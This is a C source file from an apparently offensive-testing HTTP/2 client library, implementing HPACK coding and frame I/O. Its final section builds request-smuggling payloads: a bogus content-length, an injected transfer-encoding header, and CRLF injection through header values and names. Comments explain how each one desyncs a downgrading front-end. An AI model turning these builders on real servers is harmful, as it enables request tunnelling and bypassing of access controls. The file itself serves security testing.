#define _POSIX_C_SOURCE 200809L

#include "rawhttp_/h2.h"

#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "rawhttp_/io.h"

#include "h2_tables.inc" /* rh_hpack_static[61], rh_huff_code[257], rh_huff_len[257] */

/* ===================== HPACK integer / string encoding ==================== */

/*
 * Appends an HPACK integer (RFC 7541 5.1): `prefix` supplies the high bits of
 * the first octet, N is the prefix width (1..8), `val` the value to encode.
 */
static rh_err hpack_int_enc(rh_buf *out, uint8_t prefix, int N, uint64_t val)
{
    uint8_t max = (uint8_t)((1u << N) - 1);
    if (val < max)
    {
        uint8_t b = (uint8_t)(prefix | val);
        return rh_buf_append(out, &b, 1);
    }
    uint8_t b = (uint8_t)(prefix | max);
    rh_err e = rh_buf_append(out, &b, 1);
    if (e != RH_OK) return e;
    val -= max;
    while (val >= 128)
    {
        uint8_t c = (uint8_t)((val & 0x7f) | 0x80);
        if ((e = rh_buf_append(out, &c, 1)) != RH_OK) return e;
        val >>= 7;
    }
    uint8_t c = (uint8_t)val;
    return rh_buf_append(out, &c, 1);
}

/* Literal string, NEVER Huffman (H bit = 0) - lets any bytes through verbatim. */
static rh_err hpack_str_enc(rh_buf *out, const char *s, size_t n)
{
    rh_err e = hpack_int_enc(out, 0x00, 7, n);
    if (e != RH_OK) return e;
    return n ? rh_buf_append(out, s, n) : RH_OK;
}

/* One "literal header field without indexing - new name" (RFC 7541 6.2.2). */
static rh_err hpack_field_enc(rh_buf *out, const char *name, size_t nl,
                              const char *value, size_t vl)
{
    uint8_t zero = 0x00; /* 4-bit index == 0 -> literal name follows */
    rh_err e = rh_buf_append(out, &zero, 1);
    if (e != RH_OK) return e;
    if ((e = hpack_str_enc(out, name, nl)) != RH_OK) return e;
    return hpack_str_enc(out, value, vl);
}

/* ===================== HPACK Huffman decode (RFC 7541 B) =================== */

/*
 * Bit-at-a-time canonical decode. The code is a prefix code with max length 30,
 * so we accumulate bits MSB-first and, after each bit, look for the unique
 * code of that exact length. Header strings are tiny, so the linear table scan
 * is irrelevant to performance and keeps the logic obviously correct.
 */
static int huff_decode(const unsigned char *in, size_t n, rh_buf *out)
{
    uint32_t acc = 0;
    int nbits = 0;
    for (size_t i = 0; i < n; i++)
    {
        for (int bit = 7; bit >= 0; bit--)
        {
            acc = (acc << 1) | (uint32_t)((in[i] >> bit) & 1u);
            nbits++;
            if (nbits > 30) return -1; /* no code is longer than 30 bits */
            int matched = 0;
            for (int s = 0; s < 257; s++)
            {
                if (rh_huff_len[s] == nbits && rh_huff_code[s] == acc)
                {
                    if (s == 256) return -1; /* EOS must never appear in the stream */
                    unsigned char byte = (unsigned char)s;
                    if (rh_buf_append(out, &byte, 1) != RH_OK) return -1;
                    acc = 0;
                    nbits = 0;
                    matched = 1;
                    break;
                }
            }
            (void)matched;
        }
    }
    /* trailing bits must be all-ones EOS padding, and fewer than a full code */
    if (nbits > 7) return -1;
    if (nbits > 0)
    {
        uint32_t pad = (1u << nbits) - 1u;
        if (acc != pad) return -1;
    }
    return 0;
}

/* ========================= HPACK dynamic table ============================ */

typedef struct
{
    char  *name; size_t nl;
    char  *val;  size_t vl;
} dyn_entry;

typedef struct
{
    dyn_entry *ents;   /* index 0 == most recently inserted */
    size_t     count;
    size_t     cap;
    size_t     size;       /* current size per RFC (sum of entry sizes) */
    size_t     max_size;   /* SETTINGS_HEADER_TABLE_SIZE, default 4096 */
} dyn_table;

static void dyn_init(dyn_table *d) { memset(d, 0, sizeof(*d)); d->max_size = 4096; }

static void dyn_free(dyn_table *d)
{
    for (size_t i = 0; i < d->count; i++) { free(d->ents[i].name); free(d->ents[i].val); }
    free(d->ents);
    memset(d, 0, sizeof(*d));
}

static void dyn_evict_to_fit(dyn_table *d)
{
    while (d->count > 0 && d->size > d->max_size)
    {
        dyn_entry *e = &d->ents[d->count - 1];
        d->size -= e->nl + e->vl + 32;
        free(e->name); free(e->val);
        d->count--;
    }
}

static int dyn_add(dyn_table *d, const char *name, size_t nl, const char *val, size_t vl)
{
    size_t entry_size = nl + vl + 32;
    if (entry_size > d->max_size) { /* clears table, inserts nothing */
        for (size_t i = 0; i < d->count; i++) { free(d->ents[i].name); free(d->ents[i].val); }
        d->count = 0; d->size = 0;
        return 0;
    }
    if (d->count == d->cap)
    {
        size_t nc = d->cap ? d->cap * 2 : 8;
        dyn_entry *ne = realloc(d->ents, nc * sizeof(*ne));
        if (!ne) return -1;
        d->ents = ne; d->cap = nc;
    }
    char *nn = malloc(nl ? nl : 1), *nv = malloc(vl ? vl : 1);
    if (!nn || !nv) { free(nn); free(nv); return -1; }
    if (nl) memcpy(nn, name, nl);
    if (vl) memcpy(nv, val, vl);
    memmove(&d->ents[1], &d->ents[0], d->count * sizeof(dyn_entry));
    d->ents[0].name = nn; d->ents[0].nl = nl;
    d->ents[0].val = nv; d->ents[0].vl = vl;
    d->count++;
    d->size += entry_size;
    dyn_evict_to_fit(d);
    return 0;
}

/* ===================== HPACK integer / string decode ====================== */

static int hpack_int_dec(const unsigned char *p, size_t len, size_t *i, int N, uint64_t *out)
{
    if (*i >= len) return -1;
    uint8_t max = (uint8_t)((1u << N) - 1);
    uint64_t v = p[*i] & max;
    (*i)++;
    if (v < max) { *out = v; return 0; }
    unsigned m = 0;
    uint8_t b;
    do {
        if (*i >= len) return -1;
        b = p[*i]; (*i)++;
        v += (uint64_t)(b & 0x7f) << m;
        m += 7;
        if (m > 63) return -1;
    } while (b & 0x80);
    *out = v;
    return 0;
}

/* Decodes one string literal into `out` (appended). Returns 0 / -1. */
static int hpack_str_dec(const unsigned char *p, size_t len, size_t *i, rh_buf *out)
{
    if (*i >= len) return -1;
    int huff = p[*i] & 0x80;
    uint64_t slen;
    if (hpack_int_dec(p, len, i, 7, &slen)) return -1;
    if (slen > len || *i + slen > len) return -1;
    int rc;
    if (huff) rc = huff_decode(p + *i, (size_t)slen, out);
    else      rc = rh_buf_append(out, p + *i, (size_t)slen) == RH_OK ? 0 : -1;
    *i += (size_t)slen;
    return rc;
}

/* ===================== response header-block decode ======================= */

static int lookup_name(dyn_table *d, uint64_t idx, const char **name, size_t *nl,
                       const char **val, size_t *vl)
{
    if (idx == 0) return -1;
    if (idx <= 61)
    {
        const char *n = rh_hpack_static[idx - 1].name;
        const char *v = rh_hpack_static[idx - 1].value;
        *name = n; *nl = strlen(n);
        if (val) { *val = v; *vl = strlen(v); }
        return 0;
    }
    size_t di = (size_t)(idx - 62);
    if (di >= d->count) return -1;
    *name = d->ents[di].name; *nl = d->ents[di].nl;
    if (val) { *val = d->ents[di].val; *vl = d->ents[di].vl; }
    return 0;
}

static void maybe_capture_status(rh_h2_response *resp, const char *name, size_t nl,
                                 const char *val, size_t vl)
{
    if (nl == 7 && memcmp(name, ":status", 7) == 0 && vl > 0)
    {
        int s = 0;
        for (size_t k = 0; k < vl; k++)
        {
            if (val[k] < '0' || val[k] > '9') { s = -1; break; }
            s = s * 10 + (val[k] - '0');
        }
        if (s >= 0) resp->status = s;
    }
}

static rh_err emit_field(rh_h2_response *resp, const char *name, size_t nl,
                         const char *val, size_t vl)
{
    rh_err e;
    if ((e = rh_buf_append(&resp->headers_text, name, nl)) != RH_OK) return e;
    if ((e = rh_buf_append(&resp->headers_text, ": ", 2)) != RH_OK) return e;
    if (vl && (e = rh_buf_append(&resp->headers_text, val, vl)) != RH_OK) return e;
    if ((e = rh_buf_append(&resp->headers_text, "\n", 1)) != RH_OK) return e;
    maybe_capture_status(resp, name, nl, val, vl);
    return RH_OK;
}

/*
 * Decodes a complete header block (RFC 7541 6) into resp->headers_text. Uses a
 * scratch rh_buf to materialize literal strings so static/dynamic references and
 * freshly-decoded names/values are handled uniformly.
 */
static rh_err decode_header_block(dyn_table *d, const unsigned char *p, size_t len,
                                  rh_h2_response *resp)
{
    size_t i = 0;
    while (i < len)
    {
        uint8_t b = p[i];
        if (b & 0x80) /* indexed header field */
        {
            uint64_t idx;
            if (hpack_int_dec(p, len, &i, 7, &idx)) return RH_ERR_PARSE;
            const char *n, *v; size_t nl, vl;
            if (lookup_name(d, idx, &n, &nl, &v, &vl)) return RH_ERR_PARSE;
            if (emit_field(resp, n, nl, v, vl) != RH_OK) return RH_ERR_MEM;
        }
        else if (b & 0x40) /* literal with incremental indexing */
        {
            uint64_t idx;
            if (hpack_int_dec(p, len, &i, 6, &idx)) return RH_ERR_PARSE;
            rh_buf nb, vb;
            if (rh_buf_init(&nb, 0) != RH_OK) return RH_ERR_MEM;
            if (rh_buf_init(&vb, 0) != RH_OK) { rh_buf_free(&nb); return RH_ERR_MEM; }
            const char *nm; size_t nml;
            if (idx == 0) {
                if (hpack_str_dec(p, len, &i, &nb)) { rh_buf_free(&nb); rh_buf_free(&vb); return RH_ERR_PARSE; }
                nm = nb.data; nml = nb.len;
            } else {
                const char *tv; size_t tvl;
                if (lookup_name(d, idx, &nm, &nml, &tv, &tvl)) { rh_buf_free(&nb); rh_buf_free(&vb); return RH_ERR_PARSE; }
            }
            if (hpack_str_dec(p, len, &i, &vb)) { rh_buf_free(&nb); rh_buf_free(&vb); return RH_ERR_PARSE; }
            rh_err fe = emit_field(resp, nm, nml, vb.data, vb.len);
            if (fe == RH_OK && dyn_add(d, nm, nml, vb.data, vb.len)) fe = RH_ERR_MEM;
            rh_buf_free(&nb); rh_buf_free(&vb);
            if (fe != RH_OK) return fe;
        }
        else if (b & 0x20) /* dynamic table size update */
        {
            uint64_t sz;
            if (hpack_int_dec(p, len, &i, 5, &sz)) return RH_ERR_PARSE;
            d->max_size = (size_t)sz;
            dyn_evict_to_fit(d);
        }
        else /* literal without indexing (0x00) or never-indexed (0x10) */
        {
            uint64_t idx;
            if (hpack_int_dec(p, len, &i, 4, &idx)) return RH_ERR_PARSE;
            rh_buf nb, vb;
            if (rh_buf_init(&nb, 0) != RH_OK) return RH_ERR_MEM;
            if (rh_buf_init(&vb, 0) != RH_OK) { rh_buf_free(&nb); return RH_ERR_MEM; }
            const char *nm; size_t nml;
            if (idx == 0) {
                if (hpack_str_dec(p, len, &i, &nb)) { rh_buf_free(&nb); rh_buf_free(&vb); return RH_ERR_PARSE; }
                nm = nb.data; nml = nb.len;
            } else {
                const char *tv; size_t tvl;
                if (lookup_name(d, idx, &nm, &nml, &tv, &tvl)) { rh_buf_free(&nb); rh_buf_free(&vb); return RH_ERR_PARSE; }
            }
            if (hpack_str_dec(p, len, &i, &vb)) { rh_buf_free(&nb); rh_buf_free(&vb); return RH_ERR_PARSE; }
            rh_err fe = emit_field(resp, nm, nml, vb.data, vb.len);
            rh_buf_free(&nb); rh_buf_free(&vb);
            if (fe != RH_OK) return fe;
        }
    }
    return RH_OK;
}

/* ============================ frame I/O =================================== */

#define H2_PREFACE "PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"
#define H2_MAX_FRAME 16384

enum { FT_DATA=0, FT_HEADERS=1, FT_RST=3, FT_SETTINGS=4, FT_PING=6, FT_GOAWAY=7,
       FT_WINDOW_UPDATE=8, FT_CONTINUATION=9 };
enum { FL_ACK=0x1, FL_END_STREAM=0x1, FL_END_HEADERS=0x4, FL_PADDED=0x8, FL_PRIORITY=0x20 };

static rh_err send_frame(rh_transport *t, uint8_t type, uint8_t flags, uint32_t sid,
                         const void *payload, size_t len)
{
    unsigned char h[9];
    h[0] = (unsigned char)((len >> 16) & 0xff);
    h[1] = (unsigned char)((len >> 8) & 0xff);
    h[2] = (unsigned char)(len & 0xff);
    h[3] = type;
    h[4] = flags;
    h[5] = (unsigned char)((sid >> 24) & 0x7f);
    h[6] = (unsigned char)((sid >> 16) & 0xff);
    h[7] = (unsigned char)((sid >> 8) & 0xff);
    h[8] = (unsigned char)(sid & 0xff);
    rh_err e = rh_send_all(t, h, 9);
    if (e != RH_OK) return e;
    return len ? rh_send_all(t, payload, len) : RH_OK;
}

/* Reads exactly n bytes. *closed set to 1 (and RH_OK) iff EOF hits at offset 0. */
static rh_err read_exact(rh_transport *t, unsigned char *buf, size_t n, int *closed)
{
    size_t got = 0;
    *closed = 0;
    while (got < n)
    {
        size_t r = 0;
        rh_err e = t->read(t, buf + got, n - got, &r);
        if (e != RH_OK) return e;
        if (r == 0) { if (got == 0) { *closed = 1; return RH_OK; } return RH_ERR_IO; }
        got += r;
    }
    return RH_OK;
}

typedef struct
{
    uint8_t  type, flags;
    uint32_t sid;
    unsigned char payload[H2_MAX_FRAME];
    size_t   len;
} h2_frame;

static rh_err read_frame(rh_transport *t, h2_frame *f, int *closed)
{
    unsigned char h[9];
    rh_err e = read_exact(t, h, 9, closed);
    if (e != RH_OK || *closed) return e;
    f->len   = ((size_t)h[0] << 16) | ((size_t)h[1] << 8) | h[2];
    f->type  = h[3];
    f->flags = h[4];
    f->sid   = ((uint32_t)(h[5] & 0x7f) << 24) | ((uint32_t)h[6] << 16) |
               ((uint32_t)h[7] << 8) | h[8];
    if (f->len > H2_MAX_FRAME) return RH_ERR_LIMIT; /* peer ignored our max-frame */
    if (f->len)
    {
        int c2;
        e = read_exact(t, f->payload, f->len, &c2);
        if (e != RH_OK) return e;
        if (c2) return RH_ERR_IO;
    }
    return RH_OK;
}

static void logf_frame(rh_buf *log, const char *fmt, ...)
{
    char line[256];
    va_list ap; va_start(ap, fmt);
    int n = vsnprintf(line, sizeof(line), fmt, ap);
    va_end(ap);
    if (n > 0) rh_buf_append(log, line, (size_t)n < sizeof(line) ? (size_t)n : sizeof(line) - 1);
}

/* ============================ request encode ============================== */

static rh_err encode_request_block(const rh_h2_request *req, rh_buf *out)
{
    rh_err e;
    if ((e = rh_buf_init(out, 64)) != RH_OK) return e;
    if ((e = hpack_field_enc(out, ":method", 7, req->method, strlen(req->method))) != RH_OK) goto err;
    if ((e = hpack_field_enc(out, ":scheme", 7, req->scheme, strlen(req->scheme))) != RH_OK) goto err;
    if ((e = hpack_field_enc(out, ":authority", 10, req->authority, strlen(req->authority))) != RH_OK) goto err;
    if ((e = hpack_field_enc(out, ":path", 5, req->path, strlen(req->path))) != RH_OK) goto err;
    for (size_t k = 0; k < req->header_count; k++)
    {
        const rh_h2_field *fld = &req->headers[k];
        if ((e = hpack_field_enc(out, fld->name, fld->name_len,
                                 fld->value ? fld->value : "", fld->value_len)) != RH_OK) goto err;
    }
    return RH_OK;
err:
    rh_buf_free(out);
    return e;
}

/* ============================ public API ================================== */

void rh_h2_response_free(rh_h2_response *resp)
{
    if (!resp) return;
    rh_buf_free(&resp->headers_text);
    rh_buf_free(&resp->body);
    rh_buf_free(&resp->frame_log);
}

static rh_err send_window_update(rh_transport *t, uint32_t sid, uint32_t incr)
{
    unsigned char p[4] = { (unsigned char)((incr >> 24) & 0x7f), (unsigned char)(incr >> 16),
                           (unsigned char)(incr >> 8), (unsigned char)incr };
    return send_frame(t, FT_WINDOW_UPDATE, 0, sid, p, 4);
}

rh_err rh_h2_send(rh_transport *t, const rh_h2_request *req, rh_h2_response *resp)
{
    if (!t || !req || !resp) return RH_ERR_INVAL;
    if (!req->method || !req->scheme || !req->authority || !req->path) return RH_ERR_INVAL;

    memset(resp, 0, sizeof(*resp));
    resp->status = -1;
    rh_err e;
    if ((e = rh_buf_init(&resp->headers_text, 0)) != RH_OK) return e;
    if ((e = rh_buf_init(&resp->body, 0)) != RH_OK) { rh_h2_response_free(resp); return e; }
    if ((e = rh_buf_init(&resp->frame_log, 0)) != RH_OK) { rh_h2_response_free(resp); return e; }

    dyn_table dt; dyn_init(&dt);
    rh_buf block; memset(&block, 0, sizeof(block));

    /* --- client preface + SETTINGS + a big connection window --- */
    if ((e = rh_send_all(t, H2_PREFACE, sizeof(H2_PREFACE) - 1)) != RH_OK) goto done;
    if ((e = send_frame(t, FT_SETTINGS, 0, 0, NULL, 0)) != RH_OK) goto done;
    if ((e = send_window_update(t, 0, 0x3fff0000)) != RH_OK) goto done;

    /* --- HEADERS (+ optional DATA) on stream 1 --- */
    if ((e = encode_request_block(req, &block)) != RH_OK) goto done;
    if (block.len > H2_MAX_FRAME) { e = RH_ERR_LIMIT; goto done; } /* no CONTINUATION support */

    int have_body = req->body && req->body_len > 0;
    uint8_t hflags = FL_END_HEADERS | (have_body ? 0 : FL_END_STREAM);
    if ((e = send_frame(t, FT_HEADERS, hflags, 1, block.data, block.len)) != RH_OK) goto done;

    if (have_body)
    {
        size_t off = 0;
        while (off < req->body_len)
        {
            size_t chunk = req->body_len - off;
            if (chunk > H2_MAX_FRAME) chunk = H2_MAX_FRAME;
            int last = (off + chunk == req->body_len);
            uint8_t df = last ? FL_END_STREAM : 0;
            if ((e = send_frame(t, FT_DATA, df, 1, req->body + off, chunk)) != RH_OK) goto done;
            off += chunk;
        }
    }

    /* --- read/decode server frames until the stream ends or the peer stops --- */
    rh_buf hblock; /* accumulates HEADERS + CONTINUATION fragments */
    if ((e = rh_buf_init(&hblock, 0)) != RH_OK) goto done;
    int stream_done = 0;

    while (!stream_done)
    {
        h2_frame f;
        int closed = 0;
        rh_err re = read_frame(t, &f, &closed);
        if (re == RH_ERR_TIMEOUT) { logf_frame(&resp->frame_log, "[idle timeout - peer stopped sending]\n"); break; }
        if (re != RH_OK) { e = re; rh_buf_free(&hblock); goto done; }
        if (closed) { logf_frame(&resp->frame_log, "[connection closed by peer]\n"); break; }

        switch (f.type)
        {
        case FT_SETTINGS:
            logf_frame(&resp->frame_log, "SETTINGS len=%zu%s\n", f.len, (f.flags & FL_ACK) ? " ACK" : "");
            if (!(f.flags & FL_ACK)) (void)send_frame(t, FT_SETTINGS, FL_ACK, 0, NULL, 0);
            break;
        case FT_PING:
            logf_frame(&resp->frame_log, "PING%s\n", (f.flags & FL_ACK) ? " ACK" : "");
            if (!(f.flags & FL_ACK) && f.len == 8) (void)send_frame(t, FT_PING, FL_ACK, 0, f.payload, 8);
            break;
        case FT_WINDOW_UPDATE:
            logf_frame(&resp->frame_log, "WINDOW_UPDATE sid=%u\n", f.sid);
            break;
        case FT_HEADERS:
        case FT_CONTINUATION:
        {
            size_t start = 0, plen = f.len;
            if (f.type == FT_HEADERS)
            {
                size_t padlen = 0;
                if (f.flags & FL_PADDED) { if (plen < 1) break; padlen = f.payload[0]; start += 1; plen -= 1; }
                if (f.flags & FL_PRIORITY) { if (plen < 5) break; start += 5; plen -= 5; }
                if (padlen > plen) break;
                plen -= padlen;
            }
            logf_frame(&resp->frame_log, "%s sid=%u len=%zu%s\n",
                       f.type == FT_HEADERS ? "HEADERS" : "CONTINUATION", f.sid, f.len,
                       (f.flags & FL_END_STREAM) ? " END_STREAM" : "");
            if (rh_buf_append(&hblock, f.payload + start, plen) != RH_OK) { e = RH_ERR_MEM; rh_buf_free(&hblock); goto done; }
            if (f.flags & FL_END_HEADERS)
            {
                rh_err de = decode_header_block(&dt, (const unsigned char *)hblock.data, hblock.len, resp);
                if (de != RH_OK) logf_frame(&resp->frame_log, "[HPACK decode error: %s]\n", rh_strerror(de));
                hblock.len = 0;
            }
            if ((f.flags & FL_END_STREAM) && f.sid == 1) stream_done = 1;
            break;
        }
        case FT_DATA:
        {
            size_t start = 0, plen = f.len, padlen = 0;
            if (f.flags & FL_PADDED) { if (plen < 1) break; padlen = f.payload[0]; start += 1; plen -= 1; }
            if (padlen > plen) break;
            plen -= padlen;
            logf_frame(&resp->frame_log, "DATA sid=%u len=%zu%s\n", f.sid, f.len,
                       (f.flags & FL_END_STREAM) ? " END_STREAM" : "");
            if (plen && rh_buf_append(&resp->body, f.payload + start, plen) != RH_OK) { e = RH_ERR_MEM; rh_buf_free(&hblock); goto done; }
            if (f.len)
            {
                (void)send_window_update(t, 0, (uint32_t)f.len);
                (void)send_window_update(t, f.sid, (uint32_t)f.len);
            }
            if ((f.flags & FL_END_STREAM) && f.sid == 1) stream_done = 1;
            break;
        }
        case FT_RST:
        {
            uint32_t code = f.len >= 4 ? ((uint32_t)f.payload[0] << 24 | (uint32_t)f.payload[1] << 16 |
                                          (uint32_t)f.payload[2] << 8 | f.payload[3]) : 0;
            logf_frame(&resp->frame_log, "RST_STREAM sid=%u code=%u\n", f.sid, code);
            if (f.sid == 1) { resp->got_rst = 1; resp->error_code = code; stream_done = 1; }
            break;
        }
        case FT_GOAWAY:
        {
            uint32_t code = f.len >= 8 ? ((uint32_t)f.payload[4] << 24 | (uint32_t)f.payload[5] << 16 |
                                          (uint32_t)f.payload[6] << 8 | f.payload[7]) : 0;
            logf_frame(&resp->frame_log, "GOAWAY code=%u\n", code);
            resp->got_goaway = 1; resp->error_code = code; stream_done = 1;
            break;
        }
        default:
            logf_frame(&resp->frame_log, "frame type=%u sid=%u len=%zu\n", f.type, f.sid, f.len);
            break;
        }
    }

    rh_buf_free(&hblock);
    e = RH_OK;

done:
    rh_buf_free(&block);
    dyn_free(&dt);
    if (e != RH_OK) rh_h2_response_free(resp);
    return e;
}

rh_err rh_h2_huffman_decode(const unsigned char *in, size_t n, rh_buf *out)
{
    if (!out) return RH_ERR_INVAL;
    return huff_decode(in, n, out) == 0 ? RH_OK : RH_ERR_PARSE;
}

rh_err rh_h2_hpack_decode(const unsigned char *block, size_t n, rh_buf *out_text, int *out_status)
{
    if (!block || !out_text) return RH_ERR_INVAL;
    rh_h2_response resp;
    memset(&resp, 0, sizeof(resp));
    resp.status = -1;
    rh_err e = rh_buf_init(&resp.headers_text, 0);
    if (e != RH_OK) return e;

    dyn_table dt; dyn_init(&dt);
    e = decode_header_block(&dt, block, n, &resp);
    dyn_free(&dt);
    if (e != RH_OK) { rh_buf_free(&resp.headers_text); return e; }

    *out_text = resp.headers_text; /* transfer ownership to caller */
    if (out_status) *out_status = resp.status;
    return RH_OK;
}

/* ============================ smuggle presets ============================= */

rh_err rh_h2_smuggle_parse(const char *name, rh_h2_smuggle_technique *out)
{
    if (!name || !out) return RH_ERR_INVAL;
    if (strcmp(name, "h2.cl") == 0 || strcmp(name, "cl") == 0)     { *out = RH_H2_CL;   return RH_OK; }
    if (strcmp(name, "h2.te") == 0 || strcmp(name, "te") == 0)     { *out = RH_H2_TE;   return RH_OK; }
    if (strcmp(name, "h2.crlf") == 0 || strcmp(name, "crlf") == 0) { *out = RH_H2_CRLF; return RH_OK; }
    if (strcmp(name, "h2.crlfn") == 0 || strcmp(name, "crlfn") == 0 ||
        strcmp(name, "crlf-name") == 0)                            { *out = RH_H2_CRLFN; return RH_OK; }
    return RH_ERR_PARSE;
}

void rh_h2_smuggle_free(rh_h2_smuggle *s)
{
    if (!s) return;
    free(s->fields);
    free(s->_store);
    rh_buf_free(&s->body);
    memset(s, 0, sizeof(*s));
}

rh_err rh_h2_smuggle_build(rh_h2_smuggle_technique tech, const char *smuggled,
                           long cl_override, rh_h2_smuggle *out)
{
    if (!smuggled || !*smuggled || !out) return RH_ERR_INVAL;
    memset(out, 0, sizeof(*out));
    rh_err e = rh_buf_init(&out->body, 0);
    if (e != RH_OK) return e;
    size_t sl = strlen(smuggled);

    if (tech == RH_H2_CL)
    {
        /*
         * H2.CL: the real DATA body carries `smuggled`, but we advertise a shorter
         * content-length. A front-end that downgrades copies the body AND our bogus
         * length onto the HTTP/1.1 back-end, which then reads only cl bytes and
         * treats the rest as the next request.
         */
        if ((e = rh_buf_append(&out->body, smuggled, sl)) != RH_OK) goto err;
        long cl = cl_override >= 0 ? cl_override : (long)(sl > 0 ? sl - 1 : 0);
        char clv[32];
        int n = snprintf(clv, sizeof(clv), "%ld", cl);
        if (n < 0) { e = RH_ERR_INVAL; goto err; }
        out->_store = malloc((size_t)n + 1);
        if (!out->_store) { e = RH_ERR_MEM; goto err; }
        memcpy(out->_store, clv, (size_t)n + 1);
        out->fields = calloc(1, sizeof(rh_h2_field));
        if (!out->fields) { e = RH_ERR_MEM; goto err; }
        out->fields[0] = (rh_h2_field){ "content-length", 14, out->_store, (size_t)n };
        out->field_count = 1;
        out->have_body = 1;
    }
    else if (tech == RH_H2_TE)
    {
        /*
         * H2.TE: inject transfer-encoding: chunked. HTTP/2 forbids it, but a lax
         * front-end forwards it to the back-end, which then honors chunked framing
         * on the downgraded request. Body is one chunk of `smuggled` then the
         * terminating 0-chunk - whatever follows is left dangling.
         */
        char hdr[32];
        int hn = snprintf(hdr, sizeof(hdr), "%zx\r\n", sl);
        if (hn < 0) { e = RH_ERR_INVAL; goto err; }
        if ((e = rh_buf_append(&out->body, hdr, (size_t)hn)) != RH_OK) goto err;
        if ((e = rh_buf_append(&out->body, smuggled, sl)) != RH_OK) goto err;
        if ((e = rh_buf_append(&out->body, "\r\n0\r\n\r\n", 7)) != RH_OK) goto err;
        out->fields = calloc(1, sizeof(rh_h2_field));
        if (!out->fields) { e = RH_ERR_MEM; goto err; }
        out->fields[0] = (rh_h2_field){ "transfer-encoding", 17, "chunked", 7 };
        out->field_count = 1;
        out->have_body = 1;
    }
    else if (tech == RH_H2_CRLF)
    {
        /*
         * H2.CRLF: HTTP/2 header values are binary and may legally contain CR/LF.
         * A front-end that downgrades by naively writing "name: value\r\n" splits
         * our value across the line boundary, injecting `smuggled` as its own
         * header line (or request) into the HTTP/1.1 stream.
         */
        static const char pfx[] = "x\r\n"; /* benign value, CRLF, then the smuggled bytes */
        size_t vl = (sizeof(pfx) - 1) + sl;
        out->_store = malloc(vl);
        if (!out->_store) { e = RH_ERR_MEM; goto err; }
        memcpy(out->_store, pfx, sizeof(pfx) - 1);
        memcpy(out->_store + sizeof(pfx) - 1, smuggled, sl);
        out->fields = calloc(1, sizeof(rh_h2_field));
        if (!out->fields) { e = RH_ERR_MEM; goto err; }
        /* downgraded line: "x-desync: x\r\n<smuggled>\r\n" - the smuggled bytes land on their own line */
        out->fields[0] = (rh_h2_field){ "x-desync", 8, out->_store, vl };
        out->field_count = 1;
        out->have_body = 0;
    }
    else if (tech == RH_H2_CRLFN)
    {
        /*
         * H2.CRLF via header NAME: some front-ends sanitize CR/LF in header VALUES
         * but forward them verbatim in header NAMES. We put the CR/LF payload in the
         * name (HPACK encodes it verbatim) and keep a benign value. On downgrade the
         * front-end writes "<name>: <value>\r\n", so the payload lands on its own
         * line(s) - the basis for request tunnelling / access-control bypass.
         *
         * Downgraded bytes: "x: y\r\n<smuggled>: x\r\n"
         *   -> line 1 "x: y" is a valid benign header
         *   -> <smuggled> follows on its own line(s)
         *   -> trailing ": x" is absorbed as junk by the last smuggled line.
         */
        static const char pfx[] = "x: y\r\n"; /* valid benign first header line, then CRLF */
        size_t nl = (sizeof(pfx) - 1) + sl;
        out->_store = malloc(nl);
        if (!out->_store) { e = RH_ERR_MEM; goto err; }
        memcpy(out->_store, pfx, sizeof(pfx) - 1);
        memcpy(out->_store + sizeof(pfx) - 1, smuggled, sl);
        out->fields = calloc(1, sizeof(rh_h2_field));
        if (!out->fields) { e = RH_ERR_MEM; goto err; }
        out->fields[0] = (rh_h2_field){ out->_store, nl, "x", 1 };
        out->field_count = 1;
        out->have_body = 0;
    }
    else { e = RH_ERR_INVAL; goto err; }

    return RH_OK;
err:
    rh_h2_smuggle_free(out);
    return e;
}
